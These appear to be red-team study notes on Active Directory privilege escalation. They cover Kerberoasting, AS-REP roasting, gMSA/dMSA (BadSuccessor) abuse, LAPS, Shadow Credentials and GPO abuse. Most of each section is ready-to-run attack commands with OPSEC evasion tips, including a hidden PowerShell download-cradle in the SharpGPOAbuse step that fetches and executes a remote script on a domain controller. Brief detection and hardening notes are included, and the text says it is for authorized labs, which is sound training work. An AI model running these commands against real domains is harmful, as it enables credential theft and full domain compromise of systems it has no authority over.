# 🚀 Active Directory – Privilege Escalation

> 📝 Notes on privilege escalation in Active Directory: Kerberos roasting attacks, abusing managed service accounts (gMSA / dMSA), LAPS, Shadow Credentials, and abusing GPOs through Sites, WMI Filters and GPOddity. Every technique comes with an explanation, the commands, the tools (GitHub badge), and an OPSEC rating.
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / SIEM) |

---

# 1️⃣ Kerberoasting

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)
[![GitHub](https://img.shields.io/badge/GitHub-nidem%2Fkerberoast-181717?logo=github)](https://github.com/nidem/kerberoast)

## The idea

Any user in the domain can request a **Service Ticket (TGS)** for any service that has an **SPN**. The service's part of the TGS is **encrypted with the service account's NTLM hash**. So you can request a ticket for a service account, export it, and crack the hash **offline** to get the account's plain password. Service accounts often have old, weak passwords and high privileges → a big win.

## 1.1 Find service accounts (SPN)

```powershell
# AD Module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# PowerView
Get-DomainUser -SPN | select samaccountname, serviceprincipalname
Get-NetUser -SPN
```

📌 **Explanation:** We look for user accounts with a registered `ServicePrincipalName`: these are the Kerberoastable accounts.

## 1.2 Request the hash: Rubeus

```text
# statistics only (which accounts and which encryption)
Rubeus.exe kerberoast /stats

# a specific account
Rubeus.exe kerberoast /user:svcadmin /simple

# OPSEC: only accounts that support RC4 (to avoid an encryption downgrade MDI detects)
Rubeus.exe kerberoast /stats /rc4opsec
Rubeus.exe kerberoast /user:svcadmin /simple /rc4opsec

# everything to a file
Rubeus.exe kerberoast /rc4opsec /outfile:hashes.txt

# through a Loader (in-memory)
Loader.exe -path Rubeus.exe -args kerberoast /user:USERNAME /simple /rc4opsec /outfile:hashes.txt
```

🕵️ **OPSEC:** 🟡 Requesting an **RC4 (0x17)** ticket for an account that supports AES = **encryption downgrade**, which MDI detects. Use `/rc4opsec`, which only targets accounts that **never** supported AES → no downgrade.

## 1.3 Other ways to request the hash

```powershell
# Native .NET (without tools)
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/msp-sqlreport.msp.local"

# mimikatz: exports tickets from memory
Invoke-Mimikatz -Command '"kerberos::list /export"'
klist
```

```bash
# impacket from Linux
GetUserSPNs.py wargrey.mon/grey:'digi@123' -dc-ip 192.168.1.50 -request
```

## 1.4 Crack the hash offline

```powershell
# hashcat (mode 13100 for TGS-REP)
hashcat.exe -m 13100 hashes.txt rockyou.txt

# John
john --wordlist=words.txt hashgrey.txt
```

📌 **mode 13100** is Kerberoast (TGS-REP). If the account uses AES it will be 19600/19700 and much harder to crack.

> 💡 **AS-requested Service Tickets:** there is a newer way to request a TGS without needing a valid TGT. Read the Semperis research in the references.

🛡️ **Detection and protection (from the course):**
- **Event 4769** (TGS request) filtered by: Service Name is not `krbtgt` and does not end in `$` (not a machine account), Account Name is not `machine@domain`, and **Ticket Encryption Type = `0x17`** (RC4). Many such requests from one user in a short time = Kerberoast.
- **Protection:** service account passwords **longer than 35 characters** and random, or use a **gMSA** (a 240-byte password that changes by itself), and enable AES only on the accounts.

---

# 2️⃣ AS-REP Roasting

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-HarmJ0y%2FASREPRoast-181717?logo=github)](https://github.com/HarmJ0y/ASREPRoast)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

## The idea

Kerberos normally requires **Pre-Authentication**: the user encrypts a timestamp with their hash and sends it, and the DC verifies it before returning the TGT. **If a user has "Do not require Kerberos preauthentication" enabled**, anyone can request an AS-REP for that account, and the encrypted part of the reply is **encrypted with the user's hash** → crack it offline = the user's password.

## 2.1 Find accounts with Pre-Auth turned off

```powershell
# PowerView / AD Module
Get-DomainUser -PreauthNotRequired -Verbose
Get-NetUser -PreauthNotRequired
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True}
```

```powershell
# raw PowerShell (DirectorySearcher): UAC flag 4194304 = DONT_REQ_PREAUTH
$strFilter = "(&(objectCategory=User)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
$objDomain = New-Object System.DirectoryServices.DirectoryEntry
$objSearcher = New-Object System.DirectoryServices.DirectorySearcher
$objSearcher.SearchRoot = $objDomain
$objSearcher.Filter = $strFilter
$objSearcher.PropertiesToLoad.Add("name") | Out-Null
$objSearcher.FindAll() | Format-Table
```

## 2.2 Request the hash

```powershell
# ASREPRoast module
Get-ASREPHash -UserName VPN1user -Verbose
Invoke-ASREPRoast -Verbose
Invoke-ASREPRoast -Domain wargrey.mon -Server 192.168.1.50 | select -expand Hash

# Rubeus
Rubeus.exe asreproast /user:USERNAME /format:hashcat /nowrap /outfile:asrephashes.txt
```

```bash
# impacket from Linux (without credentials, with a userlist)
GetNPUsers.py wargrey.mon/ -usersfile users.txt -dc-ip 192.168.1.50
```

## 2.3 Escalation: turn off Pre-Auth for an account you control (Targeted)

```powershell
# if you have WriteProperty on the user, set the flag with XOR, then restore it
Set-DomainObject -Identity Control1User -XOR @{useraccountcontrol=4194304} -Verbose
Get-DomainUser -PreauthNotRequired -Verbose
```

📌 **Why is this useful?** If you find an ACL such as `WriteProperty` on a user with, say, RDP access, you can turn off its Pre-Auth temporarily, crack its password, and put the flag back as it was.

## 2.4 Crack the hash

```powershell
# hashcat (mode 18200 for AS-REP)
hashcat -m 18200 asrep.txt rockyou.txt

# John
john --wordlist=10k-worst-pass.txt asrephashes.txt
```

> 💡 **From a PCAP:** if you have captured traffic, `tshark -r file.pcap -T pdml > out.pdml` and then `krbpa2john.py` (from John Jumbo) extracts the AS-REP hash.

🕵️ **OPSEC:** 🟡 The AS-REP request is logged (Event 4768). In the targeted version, changing the UAC flag is a noticeable modification; restore it after cracking.

> 🧪 **GOAD scenario (writeup: mayfly):** from Linux without any credentials, with a user list we got from a null session / OSINT: `GetNPUsers.py north.sevenkingdoms.local/ -no-pass -usersfile users.txt -format hashcat` → **`brandon.stark`** has Pre-Auth turned off → `$krb5asrep$23$brandon.stark@...` → `hashcat -m 18200 hash.txt rockyou.txt` → the password → our first domain user.

---

# 3️⃣ gMSA (Group Managed Service Account)

[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)
[![GitHub](https://img.shields.io/badge/GitHub-micahvandeusen%2FgMSADumper-181717?logo=github)](https://github.com/micahvandeusen/gMSADumper)
[![GitHub](https://img.shields.io/badge/GitHub-rvazarkar%2FGMSAPasswordReader-181717?logo=github)](https://github.com/rvazarkar/GMSAPasswordReader)
[![GitHub](https://img.shields.io/badge/GitHub-Pennyw0rth%2FNetExec-181717?logo=github)](https://github.com/Pennyw0rth/NetExec)

## The idea

A **gMSA** is a service account whose password AD manages automatically (a random 256-byte password that changes every 30 days). Its security benefit: **only the principals listed in the `PrincipalsAllowedToRetrieveManagedPassword` (or `msDS-GroupMSAMembership`) attribute can read the password**; even an admin cannot without that right. It protects against Kerberoasting (the password is complex). **Abuse:** if you gain control of a principal with read rights → you read the blob, compute the NT hash and Pass-the-Hash.

```mermaid
flowchart LR
    A[Discover gMSA accounts<br/>objectClass msDS-GroupManagedServiceAccount] --> B[Who can read the password?<br/>PrincipalsAllowedToRetrieveManagedPassword]
    B --> C[Compromise one of those principals]
    C --> D[Read the msDS-ManagedPassword blob]
    D --> E[Compute the NT hash with DSInternals]
    E --> F[Pass-the-Hash]
```

## 3.1 Discovery

```powershell
# all gMSA accounts
Get-ADServiceAccount -Filter *

# who can read the password
Get-ADServiceAccount -Identity gmsaDragon -Properties * | select PrincipalsAllowedToRetrieveManagedPassword
```

![PrincipalsAllowedToRetrieveManagedPassword](../images/20.png)
*The attribute shows which group/machine (here `CN=BRAAVOS`) is allowed to read the gMSA password: that is the target you need to control.*

## 3.2 Read the blob and compute the hash

```powershell
# read the blob (you must be an allowed principal)
$Passwordblob = (Get-ADServiceAccount -Identity gmsaDragon -Properties msDs-ManagedPassword).'msDS-ManagedPassword'
```

![Reading the msDS-ManagedPassword blob](../images/21.png)
*The blob is returned in binary form (MSDS-MANAGEDPASSWORD_BLOB). It is not directly readable and must be decoded.*

```powershell
# decode the blob and compute the NT hash with DSInternals
Import-Module C:\AD\Tools\DSInternals\DSInternals.psd1
$decodedpwd = ConvertFrom-ADManagedPasswordBlob $Passwordblob
ConvertTo-NTHash -Password $decodedpwd.SecureCurrentPassword
# or compute the Kerberos keys
ConvertTo-KerberosKey -Password $decodedpwd.SecureCurrentPassword -Salt US.TECHCORP.LOCALhostjumpone.us.techcorp.local
```

![DSInternals – computing the NT hash](../images/22.png)
*`ConvertFrom-ADManagedPasswordBlob` decoded the blob, and `ConvertTo-NTHash` produced the final NT hash.*

## 3.3 Pass-the-Hash

```text
mimikatz # sekurlsa::pth /user:gmsaDragon /domain:essos.local /ntlm:<NTLM_HASH> /run:cmd.exe
```

![mimikatz sekurlsa::pth with the gMSA hash](../images/23.png)
*PTH succeeded with the gMSA hash: you now have a session with the service account's privileges.*

## 3.4 Alternative tools (Linux)

```bash
# NetExec
netexec ldap 10.10.10.10 -u user -p pass --gmsa
# gMSADumper
python3 gMSADumper.py -u User -p Password1 -d domain.local
# bloodyAD
bloodyAD --host 10.10.10.10 -d crash.lab -u john -p 'Pass123*' get search --filter '(ObjectClass=msDS-GroupManagedServiceAccount)' --attr msDS-ManagedPassword
# GMSAPasswordReader (Windows)
GMSAPasswordReader.exe --accountname SVC_SERVICE_ACCOUNT
```

🕵️ **Note:** if you already have DA you can get the hash with DCSync, but this abuse is useful for **escalation** before you reach DA. (The **Golden gMSA**, which takes the KDS root key, is in the Persistence note.)

---

# 4️⃣ dMSA / BadSuccessor (CVE-2025)

[![GitHub](https://img.shields.io/badge/GitHub-logangoins%2FSharpSuccessor-181717?logo=github)](https://github.com/logangoins/SharpSuccessor)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## The idea

A **dMSA** (Delegated Managed Service Account) is a newer type of service account in **Windows Server 2025** that can "inherit" an old account's privileges through a **migration**. The **BadSuccessor** vulnerability (found by Yuval Gordon – Akamai) abuses this: with just **CreateChild** on any **OU**, you can create a dMSA and change two of its attributes to **impersonate any user in the domain, even a Domain Admin**.

| Attribute | Role |
|---|---|
| `msDS-GroupMSAMembership` | Who is allowed to read the account's password |
| `msDS-ManagedAccountPrecededByLink` | Which account was "replaced" by this dMSA (the target you impersonate) |

## 4.1 Find an OU with CreateChild

```powershell
# PowerView: who has CreateChild on an OU (excluding BUILTIN)
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs |
Where-Object {
    $_.ActiveDirectoryRights -match "CreateChild" -and
    $_.SecurityIdentifier -notmatch "S-1-5-32"
} | ForEach-Object {
    $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force; $_
} | Select-Object ObjectDN, IdentityName, ActiveDirectoryRights, ObjectAceType
```

## 4.2 Create a targeted dMSA with SharpSuccessor

```text
SharpSuccessor.exe add /impersonate:DMSAManager /path:"OU=DMSAHolder,DC=us,DC=techcorp,DC=local" /account:studentuser1 /name:attacker_dMSA
```

📌 **Explanation:** `/impersonate` = the user to impersonate (an admin), `/path` = the OU where you hold CreateChild, `/account` = your current account, `/name` = the name of the new dMSA.

## 4.3 Request the TGT with Rubeus

```text
Rubeus.exe tgtdeleg /nowrap
Rubeus.exe asktgs /targetuser:attacker_dmsa$ /service:krbtgt/US.TECHCORP.LOCAL /opsec /dmsa /nowrap /ptt /ticket:doIFTDCCB...
```

## 4.4 After the patch (12 August 2025)

📌 **If you still want to use it after the patch**, you also need write access to the target account to set the two extra attributes:

```powershell
Set-DomainObject -Identity DMSAManager -Set @{'msDS-SupersededManagedAccountLink'='CN=attacker_dMSA,OU=DMSAHolder,DC=us,DC=techcorp,DC=local'} -Verbose
Set-DomainObject -Identity DMSAManager -Set @{'msDS-SupersededServiceAccountState'=2} -Verbose
```

| New attribute the patch checks | Meaning |
|---|---|
| `msDS-SupersededManagedAccountLink` | Points to the dMSA that replaced it |
| `msDS-SupersededServiceAccountState` | The state of the replacement |

🕵️ **Defense:** Update all DCs to **26100.4946+** on Server 2025. Review who has CreateChild on OUs (KB5008383). 🔴 Creating a dMSA and changing its attributes is noticeable if auditing is on.

---

# 5️⃣ LAPS (Local Administrator Password Solution)

[![GitHub](https://img.shields.io/badge/GitHub-Pennyw0rth%2FNetExec-181717?logo=github)](https://github.com/Pennyw0rth/NetExec)

## The idea

**LAPS** stores the **local Administrator** password of each machine in AD and randomizes it periodically. The password is stored in **clear text** in an attribute of the machine object, and only users with explicit permission can read it. **Abuse:** if you find a user/group that can read LAPS passwords for machines → you read the local admin password and log on.

## LAPS types

| Type | Attributes |
|---|---|
| **Legacy LAPS** | `ms-Mcs-AdmPwd` (clear), `ms-Mcs-AdmPwdExpirationTime` |
| **Windows LAPS** (since April 2023) | `msLAPS-Password`, `msLAPS-EncryptedPassword`, `msLAPS-EncryptedPasswordHistory`, `msLAPS-EncryptedDSRMPassword` |

## 5.1 Discovery

```powershell
# machines with LAPS
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*)(ms-Mcs-AdmPwd=*))' | select cn

# OUs containing machines with LAPS
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | ?{($_.ObjectAceType -like 'ms-LAPS-Password') -and ($_.ActiveDirectoryRights -match 'ReadProperty')}

# who can read the clear text passwords
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | ?{($_.ObjectAceType -like 'ms-LAPS-Password') -and ($_.ActiveDirectoryRights -match 'ReadProperty')} | %{$_ | Add-Member NoteProperty 'IdentityName' (ConvertFrom-SID $_.SecurityIdentifier); $_} | select IdentityName
```

## 5.2 Read the password

```powershell
# Windows LAPS module
Get-LapsADPassword -Identity us-mailmgmt -AsPlainText

# Legacy LAPS module
Import-Module AdmPwd.PS.psd1
Get-ADOrganizationalUnit -Filter * | ForEach-Object { Find-AdmPwdExtendedRights -Identity $_.DistinguishedName } | Format-List
```

```bash
# From Linux
crackmapexec ldap 192.168.56.12 -d essos.local -u jorah.mormont -p 'H0nnor!' --module laps
```

## 5.3 Log on with the password

```text
WSMan-WinRM.exe us-mailmgmt "set computername" .\administrator <LAPS-password>
```

🕵️ **OPSEC:** 🟡 Reading the LAPS attribute is logged if auditing is enabled on it. 🔴 Logging on as local admin may be detected.

---

# 6️⃣ Shadow Credentials (msDS-KeyCredentialLink)

[![GitHub](https://img.shields.io/badge/GitHub-eladshamir%2FWhisker-181717?logo=github)](https://github.com/eladshamir/Whisker)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## The idea

The **`msDS-KeyCredentialLink`** attribute stores public keys for **Passwordless / WHfB**. If you have **GenericWrite / GenericAll** on a user or machine, you inject your own public key into that attribute → then authenticate through **PKINIT** as the target and extract its NT hash too, without knowing its password.

```mermaid
flowchart LR
    A[GenericWrite/GenericAll<br/>on the target] --> B[Inject a public key into<br/>msDS-KeyCredentialLink]
    B --> C[Request a TGT with the certificate<br/>PKINIT / asktgt]
    C --> D[getcredentials → NT hash]
    D --> E[PTH / s4u]
```

## Requirements
- **AD CS** (or Key Trust when there is no ADCS).
- **PKINIT** support and at least one DC on Server 2016+.
- **GenericWrite / GenericAll** on the target object (or membership in Key Admins / Enterprise Key Admins).

## 6.1 Windows (Whisker + Rubeus)

```powershell
# confirm the permission
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "StudentUsers"}

# add the Shadow Credential
Whisker.exe add /target:supportXuser

# request a TGT with the certificate and extract the hash
Rubeus.exe asktgt /user:supportXuser /certificate:MIIJuAIB... /password:"1OT0qA..." /domain:us.techcorp.local /dc:US-DC.us.techcorp.local /getcredentials /show /nowrap
```

## 6.2 Targeting a machine (Computer Object) + S4U

```powershell
Whisker.exe add /target:us-helpdesk$
Rubeus.exe asktgt /user:us-helpdesk$ /certificate:MIIJ0A... /password:"ViGFoZ..." /domain:us.techcorp.local /dc:US-DC.us.techcorp.local /getcredentials /show
# impersonate an admin on the machine
Rubeus.exe s4u /dc:us-dc.us.techcorp.local /ticket:doIGkD... /impersonateuser:administrator /ptt /self /altservice:cifs/us-helpdesk
```

## 6.3 Linux (Certipy)

```bash
certipy shadow auto -u khal.drogo@essos.local -p 'horse' -account 'viserys.targaryen'
certipy shadow auto -u viserys.targaryen@essos.local -hashes 'd96a55df...' -account 'jorah.mormont'
```

📌 **ACL chain:** if `khal` has GenericWrite on `viserys`, and `viserys` has GenericWrite on `jorah` → you can hop between them with Shadow Credentials step by step.

🕵️ **OPSEC:** 🟡 Changes to `msDS-KeyCredentialLink` are logged (Event 5136). Clean, because it uses legitimate PKINIT.

# 7️⃣ GPO Abuse through AD Sites

[![GitHub](https://img.shields.io/badge/GitHub-FSecureLABS%2FSharpGPOAbuse-181717?logo=github)](https://github.com/FSecureLABS/SharpGPOAbuse)

## The idea

An **AD Site** is a logical representation of the physical network (subnets + DCs + replication). You can **link a GPO to a whole Site**. If you find **GenericWrite on a GPO linked to a Site containing a DC** → you edit the GPO to add a scheduled task that runs on the DC and gives you DCSync.

## 7.1 Discovery

```powershell
# the Sites and the GPOs linked to them
Import-Module ActiveDirectory.psd1
Get-ADReplicationSite -Server eu.local
Get-ADReplicationSite -Server eu.local -Properties gpLink

# the subnet and the machines in it
Get-ADReplicationSubnet -Server eu.local -Filter *
Get-ADComputer -Server eu.local -Filter * -Properties IPv4Address | ?{$_.IPv4Address -like "192.168.12.*"} | select Name, IPv4Address

# interesting ACLs on the GPO
Find-InterestingDomainAcl -Domain eu.local -SearchBase "CN={GUID},CN=Policies,CN=System,DC=eu,DC=local" -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'storagesvc'}
```

## 7.2 Exploitation: SharpGPOAbuse

```text
SharpGPOAbuse.exe --AddComputerTask --TaskName 'Svc' --Author techsys\admin --Command "cmd.exe" --Arguments "/c powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://192.168.100.10/adddcsync.ps1'))\"" --GPOName TECHSYS-DC-SITE --Domain techsys.corp --DomainController sys-dc.techsys.corp --Force
```

📌 **Next:** wait for `gpupdate` on the DC (or force it), the script will give `storagesvc` DCSync rights, and then:

```powershell
# request a new ticket and run DCSync
Get-ADReplAccount -SamAccountName administrator -Server eu-dc.eu.local
```

🕵️ **OPSEC:** 🔴 Editing a GPO + a scheduled task on a DC = very loud. DCSync is detected by MDI.

---

# 8️⃣ WMI Filters Abuse

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

## The idea

A **WMI Filter** is linked to a GPO to decide which machines the GPO applies to (a WMI condition). If you have **WriteProperty on the WMI Filter**, you can **change the condition** to widen (or narrow) the machines the GPO applies to → steering a policy to machines it was never meant for.

```mermaid
flowchart LR
    A[WriteProperty on the WMI Filter] --> B[Change the WQL condition]
    B --> C[The GPO applies to new machines<br/>based on the condition you wrote]
    C --> D[Execution/escalation on those machines]
```

![WMI Filter Abuse: steering the GPO to new machines](../images/wmi-filter-abuse.svg)
*By changing the filter's WQL condition, you decide which machines satisfy it → so the GPO (which may add your user to local admins) applies to the machines you chose.*

## 8.1 Discovery

```powershell
# which GPOs use a WMI filter
(Get-DomainObject -SearchBase "CN=Policies,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=groupPolicyContainer)" | ?{$_.gpcwqlfilter -ne $null}).Displayname

# who can modify the WMI filter
Get-DomainObjectAcl -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" | ?{$_.ActiveDirectoryRights -like "*WriteProperty*"} | %{ConvertFrom-SID $_.SecurityIdentifier}

# the contents of the WMI filter
Get-DomainObject -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=us,DC=techcorp,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" -Properties name,mswmi-name,mswmi-parm2 | fl
```

## 8.2 The modification

```powershell
# change the filter's WQL condition (example: the GPO applies when Event 4625 appears with specific text in it)
Set-DomainObject -Identity "{GPO-GUID}" -Set @{ 'mswmi-parm2' = "1;3;10;120;WQL;root\CIMv2;SELECT EventCode FROM Win32_NTLogEvent WHERE Logfile='Security' AND EventCode=4625 AND Message LIKE '%LetMeAdConnectIn%';" } -Verbose
```

📌 **Explanation:** `mswmi-parm2` is the WQL condition. Once changed, the GPO (which may add your user to a local admins group) applies to any machine that satisfies the condition you wrote.

🕵️ **OPSEC:** 🟡 Changing a WMI filter is uncommon, so it may draw attention. Monitor changes to `msWMI-Som` objects.

---

# 9️⃣ GPO Abuse – GPOddity (NTLM Relay + gPCFileSysPath)

[![GitHub](https://img.shields.io/badge/GitHub-synacktiv%2FGPOddity-181717?logo=github)](https://github.com/synacktiv/GPOddity)
[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

## The idea

Every GPO has two parts: the **GPC** (an object in LDAP with the general settings and the `gPCFileSysPath` attribute) and the **GPT** (the actual files in SYSVOL: scripts, scheduled tasks, and so on). Machines read `gPCFileSysPath` to find out where to get the GPT.

**GPOddity:** if you have write access to the **GPC only** (in LDAP), for example through an **NTLM relay** of an account with **WriteDACL** on the GPO, you change `gPCFileSysPath` to point to **your own SMB share** holding a malicious GPT (a scheduled task). Machines linked to the GPO pull the policy from you and run it as **SYSTEM**. The advantage: **no need to write to SYSVOL** at all.

🕵️ **OPSEC:** 🔴 Pointing `gPCFileSysPath` to a path outside SYSVOL is highly abnormal (Event 5136 on the GPC), and the NTLM relay is detected by MDI. ⚠️ **Restore** `gPCFileSysPath` to its original value after exploitation (GPOddity does this when you stop it with Ctrl+C).

🛡️ **Protection:** **LDAP Signing + Channel Binding** (they block relaying to LDAP/LDAPS), remove WriteDACL on GPOs from anyone outside Tier-0, and use SMB signing.

## 9.1 Editing the GPO directly (GenericAll): the AppLocker example

If you have **GenericAll / GenericWrite** on the GPO itself (no relay needed), you can edit it with the ordinary **GPMC**:

🕵️ **OPSEC:** 🔴 The course itself says editing a GPO is **not OPSEC safe**, though threat actors still do it often. Any change raises the version number and is logged (Event 5136).

---

# 📚 References

- [HackTricks – Kerberoast](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberoast.html)
- [HackTricks – ASREPRoast](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/asreproast.html)
- [The Hacker Recipes – Kerberoasting](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast)
- [The Hacker Recipes – ASREProasting](https://www.thehacker.recipes/ad/movement/kerberos/asreproast)
- [harmj0y – Roasting AS-REPs](https://blog.harmj0y.net/activedirectory/roasting-as-reps/)
- [XPN – Kerberos Attacks Part 1](https://blog.xpnsec.com/kerberos-attacks-part-1/) · [Part 2](https://blog.xpnsec.com/kerberos-attacks-part-2/)
- [Semperis – AS-requested Service Tickets](https://www.semperis.com/blog/new-attack-paths-as-requested-sts/)
- [Akamai – Abusing dMSA (BadSuccessor)](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [The Hacker Recipes – gMSA / GoldenGMSA](https://www.thehacker.recipes/ad/movement/dacl/read-gmsa-password)
- [SpecterOps – Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)
- [IFCR – Certipy 2.0 (Shadow Credentials / Golden Certificates)](https://research.ifcr.dk/certipy-2-0-bloodhound-new-escalations-shadow-credentials-golden-certificates-and-more-34d1c26f0dc6)
- [GitHub – jwardsmith/Active-Directory-Exploitation](https://github.com/jwardsmith/Active-Directory-Exploitation)

